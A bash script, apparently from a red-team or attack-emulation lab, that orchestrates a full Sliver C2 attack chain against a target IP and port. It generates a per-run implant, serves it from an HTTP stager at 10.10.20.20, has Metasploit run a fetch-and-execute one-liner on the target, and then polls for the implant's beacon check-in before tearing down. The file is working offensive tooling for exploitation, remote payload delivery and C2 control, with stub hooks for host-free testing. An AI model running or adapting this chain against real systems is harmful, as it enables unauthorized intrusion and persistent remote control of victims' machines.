#!/usr/bin/env bash
###############################################################################
# sliver_c2.sh <transport> <exploit> <target_ip> <target_port> <os> <run_id>
#
# Orchestrates one real-framework C2 chain for run_framework_attack:
#   prep (sliver-py: ensure listener + generate per-run implant)
#   -> start an operator-owned HTTP stager on an OS-assigned port
#   -> deliver (msf exploit runs the fetch+exec stager one-liner)
#   -> confirm (poll THIS run's beacon/session, post-ex, dwell)
#   -> teardown (trap on EXIT INT TERM: kill the owned stager + msf child)
#
# Exit 0 iff confirm reported checked_in (Sub-project 0 then logs success).
# SLIVER_RESULTS (the run results dir) must be exported by the caller.
# Stub hooks (SLIVER_PY_STUB / SLIVER_MSF_STUB / SLIVER_CONFIRM) let the
# teardown test run host-free while keeping the REAL stager and trap.
###############################################################################
set -euo pipefail

transport="$1"; exploit="$2"; tip="$3"; tport="$4"; os_="$5"; run_id="$6"

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO="$(cd "$HERE/../.." && pwd)"
cd "$REPO"

RES="${SLIVER_RESULTS:?SLIVER_RESULTS (run results dir) required}"
PY="$HOME/.sliver-venv/bin/python"

STAGER_PID=""
MSF_PID=""
cleanup() {
    local rc=$?
    [ -n "$MSF_PID" ] && kill "$MSF_PID" 2>/dev/null || true
    [ -n "$STAGER_PID" ] && kill "$STAGER_PID" 2>/dev/null || true
    [ -n "$STAGER_PID" ] && wait "$STAGER_PID" 2>/dev/null || true
    exit "$rc"
}
trap cleanup EXIT INT TERM

# run_start BEFORE any delivery: this run's beacon checks in only AFTER delivery,
# so its first_contact is always >= run_start, while a prior run's beacon (which
# checked in earlier) is correctly rejected by the first_contact floor.
run_start="$(date +%s)"

name="$("$PY" -c "import sys;sys.path.insert(0,'.');from attacks.sliver.sliver_c2 import implant_name as n;print(n('$transport','$os_','$tip','$run_id'))")"

# 1. prep: ensure the C2 listener and generate this run's implant.
if [ "${SLIVER_PY_STUB:-}" = 1 ]; then
    _sdir="$(mktemp -d)"; : > "$_sdir/$name"
    prep_json="{\"implant_name\":\"$name\",\"stager_path\":\"$_sdir/$name\"}"
else
    prep_json="$("$PY" attacks/sliver/sliver_c2.py prep \
        --transport "$transport" --os "$os_" --name "$name" \
        --run-id "$run_id" --target-ip "$tip")"
fi
sdir="$("$PY" -c "import json,sys,os;print(os.path.dirname(json.loads(sys.argv[1])['stager_path']))" "$prep_json")"

# 2. owned HTTP stager on an OS-assigned port (direct child, not a subshell, so
#    STAGER_PID is the real server pid). Record port+pid BEFORE delivery.
portfile="$(mktemp)"
"$PY" "$REPO/attacks/sliver/stager_serve.py" "$sdir" "$portfile" & STAGER_PID=$!
sport=""
for _ in $(seq 1 50); do
    if [ -s "$portfile" ]; then sport="$(cat "$portfile")"; break; fi
    sleep 0.1
done
printf 'stager_port=%s\nhttp_stager_pid=%s\n' "$sport" "$STAGER_PID" > "$RES/stager.pid"
url="http://10.10.20.20:${sport}/${name}"

STAGE_CMD="$("$PY" -c "import sys;sys.path.insert(0,'.');from attacks.sliver.sliver_c2 import build_stager_cmd as b;print(b('$os_','$url','$name'))")"

# 3. deliver via msfconsole (the wrapper substitutes %%STAGE_CMD%% literally).
if [ "${SLIVER_MSF_STUB:-}" = 1 ]; then
    sleep "${SLIVER_MSF_DELAY:-0}"
else
    STAGE_CMD="$STAGE_CMD" bash attacks/metasploit/msf_wrapper.sh \
        "attacks/metasploit/rc/${exploit}_sliver.rc" "$tip" "$tport" "$RES" & MSF_PID=$!
    # msf exit code is intentionally ignored: only confirm can succeed the run.
    wait "$MSF_PID" || true; MSF_PID=""
fi

# 4. confirm: only confirm can succeed the run.
if [ "${SLIVER_PY_STUB:-}" = 1 ]; then
    sleep "${SLIVER_CONFIRM_DELAY:-10}"
    [ "${SLIVER_CONFIRM:-false}" = true ] && exit 0 || exit 1
else
    if "$PY" attacks/sliver/sliver_c2.py confirm --name "$name" --run-id "$run_id" \
        --timeout "${SLIVER_CONFIRM_TIMEOUT:-120}" --run-start "$run_start" \
        --dwell "${SLIVER_DWELL:-3}"; then
        exit 0
    else
        exit 1
    fi
fi
